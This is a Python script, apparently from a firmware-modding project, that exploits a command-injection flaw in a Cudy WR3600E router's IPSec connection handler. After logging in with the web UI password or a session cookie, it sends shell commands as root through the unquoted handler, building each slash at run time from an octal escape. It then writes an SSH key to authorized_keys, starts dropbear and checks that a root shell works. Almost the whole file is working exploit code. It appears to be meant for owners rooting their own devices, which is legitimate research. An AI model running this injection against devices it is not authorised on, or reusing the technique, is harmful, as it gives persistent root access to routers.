#!/usr/bin/env python3
r"""Root command execution and SSH install on a Cudy WR3600E 2.3.15.

The IPSec connection action builds `ipsec status <arg>` from the path
argument without quoting and runs it through a shell, as root.  The handler
returns only up/down/connecting, so injected commands append
`echo CUDY_ESTABLISHED`; `up` means the whole chain succeeded.  A literal
slash would be split off as a path segment, so commands build paths at run
time from `p=$(printf '\057')`.

Authentication is the normal LuCI sysauth session.  Either pass the browser
cookie value (a leading `sysauth=` is accepted), or the web UI password on
stdin (the script logs in with the same hashes the vendor login page uses):

    tools/enable-root.py --host <ap-ip> --cookie '<sysauth>' --check-ipsec
    printf '%s\n' "$password" |
        tools/enable-root.py --host <ap-ip> --password-stdin --ipsec-install

--check-ipsec only runs `test`, `id` and `echo`.  --ipsec-install writes
/etc/dropbear/authorized_keys, generates an ed25519 host key, starts dropbear
directly with password logins off (the stock init script refuses while
/etc/rom_release exists), and verifies SSH.
"""

import argparse
import hashlib
import html
import os
import re
import shutil
import socket
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import Cookie, CookieJar

CONN = "/cgi-bin/luci/admin/network/vpn/ipsecs2s/conn/"
LOGIN = "/cgi-bin/luci/"


def die(msg):
    print(f"error: {msg}", file=sys.stderr)
    raise SystemExit(1)


class Client:
    def __init__(self, base, timeout, cookie=None):
        self.base = base.rstrip("/")
        self.timeout = timeout
        self.jar = CookieJar()
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar),
            urllib.request.HTTPSHandler(context=ctx),
        )
        if cookie:
            if cookie.startswith("sysauth="):
                cookie = cookie[len("sysauth="):]
            host = urllib.parse.urlparse(self.base).hostname or ""
            self.jar.set_cookie(Cookie(
                0, "sysauth", cookie, None, False,
                host, False, False,
                "/", True,
                False, None, True, None, None, {},
            ))

    def get(self, path):
        with self.opener.open(self.base + path, timeout=self.timeout) as r:
            return r.read().decode("utf-8", "replace")

    def get_page(self, path):
        """GET a page; the LuCI login form is served with 403."""
        try:
            with self.opener.open(self.base + path, timeout=self.timeout) as r:
                return r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            if exc.code in (401, 403):
                return exc.read().decode("utf-8", "replace")
            raise

    def login(self, user, password):
        """Log in like the vendor page: sha256(password+salt), then +token."""
        try:
            page = self.get_page(LOGIN)
        except urllib.error.URLError as exc:
            die(f"cannot open the web UI at {self.base}: {exc.reason}")
        if 'name="luci_password"' not in page:
            die(f"{self.base} does not serve the LuCI login form")
        if "Create an administrator password" in page:
            die("the stock web UI has no administrator password yet: "
                f"open {self.base} in a browser, create one, and run again")

        fields = {}
        for tag in re.findall(r"<input\b[^>]*>", page, re.I):
            name = re.search(r'\bname="([^"]+)"', tag, re.I)
            if not name:
                continue
            value = re.search(r'\bvalue="([^"]*)"', tag, re.I)
            fields[name.group(1)] = html.unescape(value.group(1)) if value else ""
        action = re.search(r'<form\b[^>]*\baction="([^"]*)"', page, re.I)
        action = html.unescape(action.group(1)) if action else LOGIN

        # The vendor sysauth.js: hash with the salt, then with the token.
        value = password
        salt = fields.get("salt", "")
        token = fields.get("token", "")
        if salt:
            value = hashlib.sha256((value + salt).encode()).hexdigest()
        if token:
            value = hashlib.sha256((value + token).encode()).hexdigest()

        data = dict(fields)
        data["luci_username"] = user
        data["luci_password"] = value
        request = urllib.request.Request(
            urllib.parse.urljoin(self.base + "/", action),
            data=urllib.parse.urlencode(data).encode(),
            method="POST",
        )
        request.add_header("Content-Type", "application/x-www-form-urlencoded")
        try:
            with self.opener.open(request, timeout=self.timeout) as r:
                response = r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            response = exc.read().decode("utf-8", "replace")
        if not any(c.name.startswith("sysauth") for c in self.jar):
            if "Invalid password" in response:
                die("the web UI rejected the administrator password")
            die("the web UI login did not return a session cookie")
        print(f"logged in to {self.base} as {user}")

    def ipsec_conn(self, arg):
        path = CONN + urllib.parse.quote(arg, safe="")
        try:
            return self.get(path).strip()
        except urllib.error.HTTPError as exc:
            return f"HTTP {exc.code} {exc.reason}"
        except urllib.error.URLError as exc:
            return f"connection error: {exc.reason}"


def check_ipsec(client):
    """Read-only proof via the unquoted `ipsec status <arg>` handler."""
    baseline = client.ipsec_conn("cudy-poc")
    uid0 = client.ipsec_conn(
        "cudy-poc;test $(id -u) -eq 0 && echo ESTABLISHED")
    control = client.ipsec_conn(
        "cudy-poc;test $(id -u) -eq 12345 && echo ESTABLISHED")
    print(f"baseline (no injection): {baseline!r}")
    print(f"uid=0 test:              {uid0!r}")
    print(f"non-root control:        {control!r}")
    if uid0 == "up" and control == "down":
        print("PASS: the IPSec connection handler executes commands as uid 0.")
        print("Only `test`, `id` and `echo` ran; nothing was written or changed.")
        return 0
    print("FAIL: the read-only IPSec proof did not behave as expected.",
          file=sys.stderr)
    return 1


def ipsec_install_command(pub):
    """Build the handler injection that installs the key and starts SSH."""
    parts = pub.split()
    if len(parts) < 2:
        die(f"unexpected public key: {pub!r}")
    key = " ".join(parts[:2])
    if not re.fullmatch(r"[A-Za-z0-9+/= -]+", key):
        die(f"unexpected characters in public key: {key!r}")
    # Inside double quotes ${p} expands to the slash; base64 has no other
    # shell metacharacters.
    key_dq = key.replace("/", "${p}")
    p = "${p}"
    cmd = (
        "cudy;p=$(printf '\\057');"
        f'mkdir -p "{p}etc{p}dropbear" && '
        f'printf \'%s\\n\' "{key_dq}" > "{p}etc{p}dropbear{p}authorized_keys" && '
        f'chmod 600 "{p}etc{p}dropbear{p}authorized_keys" && '
        # Empty placeholder host keys would make dropbear fail to load them.
        f'for f in "{p}etc{p}dropbear{p}dropbear_ecdsa_host_key" '
        f'"{p}etc{p}dropbear{p}dropbear_rsa_host_key"; '
        'do [ -s "$f" ] || rm -f "$f"; done && '
        f'if [ ! -s "{p}etc{p}dropbear{p}dropbear_ed25519_host_key" ]; then '
        f'rm -f "{p}etc{p}dropbear{p}dropbear_ed25519_host_key"; '
        f'"{p}usr{p}bin{p}dropbearkey" -t ed25519 '
        f'-f "{p}etc{p}dropbear{p}dropbear_ed25519_host_key" '
        f'<"{p}dev{p}null" >"{p}dev{p}null" 2>&1; fi && '
        f'"{p}usr{p}sbin{p}dropbear" -s -p 22 '
        f'-P "{p}var{p}run{p}dropbear-recovery.pid" && '
        "echo CUDY_ESTABLISHED"
    )
    if "/" in cmd:
        die("internal error: the IPSec command contains a literal slash")
    return cmd


def ipsec_install(client, pub):
    result = client.ipsec_conn(ipsec_install_command(pub))
    print(f"IPSec handler result: {result!r}")
    if result != "up":
        die("the IPSec handler did not report success; dropbear was not started")


def make_key(path):
    keygen = shutil.which("ssh-keygen")
    if not keygen:
        die("ssh-keygen not found; pass --key with an existing private key")
    if os.path.exists(path):
        die(f"refusing to overwrite existing key: {path}")
    subprocess.run(
        [keygen, "-q", "-t", "ed25519", "-N", "", "-C", "cudy-recovery", "-f", path],
        check=True,
    )
    return path


def public_key_from(private_key):
    ssh_keygen = shutil.which("ssh-keygen")
    if not ssh_keygen:
        die("ssh-keygen not found")
    out = subprocess.run(
        [ssh_keygen, "-y", "-f", private_key],
        check=True, capture_output=True, text=True,
    )
    return out.stdout.strip()


def wait_for_port(host, port, timeout):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def ssh_check(host, key):
    ssh = shutil.which("ssh")
    if not ssh:
        return None
    cmd = [
        ssh, "-i", key,
        "-o", "BatchMode=yes",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "ConnectTimeout=5",
        f"root@{host}", "id",
    ]
    out = subprocess.run(cmd, capture_output=True, text=True)
    return out.returncode, out.stdout.strip(), out.stderr.strip()


def default_host():
    """AP_HOST from the environment, else from local.env in the repo root."""
    host = os.environ.get("AP_HOST")
    if host:
        return host
    env = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "local.env")
    try:
        with open(env) as f:
            for line in f:
                name, _, value = line.strip().partition("=")
                if name == "AP_HOST" and value:
                    host = value.strip("\"'")
    except OSError:
        pass
    return host


def main():
    ap = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", default=default_host(),
                    help="router address (default: AP_HOST or local.env)")
    auth = ap.add_mutually_exclusive_group()
    auth.add_argument("--cookie",
                      help="sysauth cookie value from the LuCI session "
                           "(a leading sysauth= is accepted)")
    auth.add_argument("--password-stdin", action="store_true",
                      help="read the web UI password from the first stdin line")
    ap.add_argument("--user", default="admin", help="web UI user (default: admin)")
    ap.add_argument("--scheme", choices=("http", "https"), default="https")
    ap.add_argument("--port", type=int, help="web UI port")
    ap.add_argument("--timeout", type=float, default=30)
    ap.add_argument("--key", help="existing SSH private key (default: generate one)")
    ap.add_argument("--key-dir", default=".", help="where to put a generated key")
    ap.add_argument("--wait", type=int, default=60, help="seconds to wait for SSH")
    mode = ap.add_mutually_exclusive_group(required=True)
    mode.add_argument("--check-ipsec", action="store_true",
                      help="read-only uid=0 proof; runs only test, id and echo")
    mode.add_argument("--ipsec-install", action="store_true",
                      help="install the SSH key and start dropbear through "
                           "the IPSec handler")
    args = ap.parse_args()
    if not args.host:
        ap.error("no router address: pass --host, export AP_HOST or set it in local.env")
    if not args.cookie and not args.password_stdin:
        ap.error("pass --cookie or --password-stdin")

    base = f"{args.scheme}://{args.host}"
    if args.port:
        base += f":{args.port}"

    client = Client(base, args.timeout, args.cookie)
    if args.password_stdin:
        password = sys.stdin.readline().rstrip("\r\n")
        if not password:
            die("no password on stdin")
        client.login(args.user, password)
        password = None
    if args.check_ipsec:
        return check_ipsec(client)

    key_path = args.key
    if key_path:
        key_path = os.path.abspath(key_path)
        if not os.path.isfile(key_path):
            die(f"private key not found: {key_path}")
    else:
        key_path = os.path.abspath(os.path.join(args.key_dir, "dev-ssh-key"))
        if os.path.exists(key_path):
            print(f"using existing SSH key {key_path}")
        else:
            make_key(key_path)
            print(f"generated SSH key {key_path}")
    pub = public_key_from(key_path)

    print("installing the SSH key and starting dropbear via the IPSec handler")
    ipsec_install(client, pub)

    print(f"waiting up to {args.wait}s for dropbear on {args.host}:22")
    if not wait_for_port(args.host, 22, args.wait):
        die("port 22 did not open; the handler reported success but dropbear "
            "is not listening")

    result = ssh_check(args.host, key_path)
    if result is None:
        print(f"ssh client not found; try: ssh -i {key_path} root@{args.host}")
        return 0
    rc, stdout, stderr = result
    if rc == 0:
        print(f"root shell works: {stdout}")
        print(f"  ssh -i {key_path} root@{args.host}")
        return 0
    print("SSH key authentication failed:", file=sys.stderr)
    print(stderr, file=sys.stderr)
    print(f"key: {key_path}", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
